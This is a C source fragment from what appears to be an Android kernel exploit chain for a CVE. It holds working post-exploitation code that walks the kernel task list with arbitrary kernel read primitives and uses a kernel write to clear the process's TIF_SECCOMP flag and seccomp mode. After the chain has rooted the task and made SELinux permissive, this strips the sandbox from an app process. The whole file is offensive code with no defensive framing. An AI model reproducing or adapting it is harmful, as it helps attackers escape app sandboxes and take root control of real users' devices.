/*
 * App-context support for CVE-2026-143204.
 *
 * A zygote-spawned app process has a seccomp filter that kills
 * finit_module(2) and mount(2).  The core chain only needs kread after
 * write #2; for that window kread_addrs() switches to a ns_capable kprobe
 * triggered by prlimit64() on a different-uid task.  Once the core chain
 * has rooted the task and SElinux is permissive, this file locates the
 * current task_struct through init_task.tasks (newest tasks are at the
 * tail), clears TIF_SECCOMP, and clears task->seccomp.mode.  Children
 * forked afterwards inherit no filter, so the normal shell-trigger
 * finit_module kprobe and the KSU late-load mount/finit_module path work.
 *
 * The shell/root path never enters this file (Seccomp: 0).
 */
#ifndef UAR_APPMODE_INC
#define UAR_APPMODE_INC

#define APP_TASK_WALK_LIMIT 8192U

static int app_find_current_task(uint64_t slide, uint64_t cred,
                                 uint64_t *task_out)
{
    uint64_t init = g_prof.sym_init_task + slide;
    uint64_t head = init + g_prof.task_tasks_off;
    uint64_t prev = 0, addr = head + 8ULL;
    long tid = (long)syscall(__NR_gettid);
    unsigned int i;

    if (kread_addrs(&addr, 1, &prev) != 0) {
        sb_log("[*] app: task list head kread failed\n");
        return -1;
    }
    for (i = 0; i < APP_TASK_WALK_LIMIT; i++) {
        uint64_t task;
        uint64_t addrs[3], vals[3];

        if (prev == head)
            break;
        if ((prev >> 48) != 0xffffULL || (prev & 7ULL) != 0) {
            sb_log("[*] app: bad task list pointer %#" PRIx64 "\n", prev);
            return -1;
        }
        task = prev - g_prof.task_tasks_off;
        addrs[0] = task + g_prof.task_tasks_off + 8ULL; /* list.prev */
        addrs[1] = task + g_prof.task_pid_off;
        addrs[2] = task + g_prof.task_cred_off;
        if (kread_addrs(addrs, 3, vals) != 0) {
            sb_log("[*] app: task entry kread failed at %#" PRIx64 "\n", task);
            return -1;
        }
        if ((uint32_t)vals[1] == (uint32_t)tid) {
            if (vals[2] != cred) {
                sb_log("[*] app: tid %ld task cred mismatch %#" PRIx64
                       " expected %#" PRIx64 "\n",
                       tid, vals[2], cred);
                return -1;
            }
            *task_out = task;
            sb_log("[*] app current task=%#" PRIx64 " tid=%ld (walk=%u)\n",
                   task, tid, i + 1U);
            return 0;
        }
        prev = vals[0];
    }
    sb_log("[*] app: current task tid=%ld not found after %u entries\n",
           tid, i);
    return -1;
}

static int app_clear_current_seccomp(uint64_t slide, uint64_t cred,
                                     const struct sock_filter *filter,
                                     const int cpus[RECLAIM_CPU_COUNT])
{
    uint64_t task = 0, addrs[2], vals[2], bit;
    uint32_t mode;
    int saw_set = 0;

    if (!kread_app_mode_active())
        return 0;
    sb_log("[*] app seccomp filter detected (Seccomp=%d)\n",
           kread_probe_seccomp_mode());
    if (app_find_current_task(slide, cred, &task) != 0)
        return -1;

    addrs[0] = task + g_prof.task_flags_off;
    addrs[1] = task + g_prof.task_seccomp_off;
    if (kread_addrs(addrs, 2, vals) != 0) {
        sb_log("[*] app: flags/seccomp kread failed\n");
        return -1;
    }
    if (g_prof.tif_seccomp_bit >= 32U) {
        sb_log("[*] app: invalid TIF_SECCOMP bit %u\n",
               g_prof.tif_seccomp_bit);
        return -1;
    }
    bit = 1ULL << g_prof.tif_seccomp_bit;
    mode = (uint32_t)vals[1];
    sb_log("[*] app task=%#" PRIx64 " flags=%#" PRIx64
           " seccomp.mode=%u\n", task, vals[0], mode);

    /* Clear the hot thread flag first so syscall entry stops running the
     * filter; then clear the mode so fork() does not re-arm TIF_SECCOMP. */
    if (vals[0] & bit) {
        saw_set = 1;
        if (!do_stage_b_write(slide, task + g_prof.task_flags_off,
                              (uint32_t)bit, "app.TIF_SECCOMP",
                              filter, cpus)) {
            sb_log("[*] app: TIF_SECCOMP write failed\n");
            return -1;
        }
    }
    if (mode != 0U) {
        saw_set = 1;
        if (!do_stage_b_write(slide, task + g_prof.task_seccomp_off,
                              mode, "app.seccomp.mode", filter, cpus)) {
            sb_log("[*] app: seccomp.mode write failed\n");
            return -1;
        }
    }
    if (!saw_set)
        sb_log("[*] app: seccomp already clear\n");

    if (kread_addrs(addrs, 2, vals) != 0) {
        sb_log("[*] app: seccomp clear verify kread failed\n");
        return -1;
    }
    if ((vals[0] & bit) != 0 || (uint32_t)vals[1] != 0U) {
        sb_log("[*] app: seccomp clear verify failed flags=%#" PRIx64
               " mode=%u\n", vals[0], (uint32_t)vals[1]);
        return -1;
    }

    /* Additional finit_module() triggers are filter-free from here. */
    kread_set_app_mode(0);
    sb_log("[+] app seccomp bypassed: TIF_SECCOMP=0 seccomp.mode=0\n");
    return 0;
}

#endif /* UAR_APPMODE_INC */
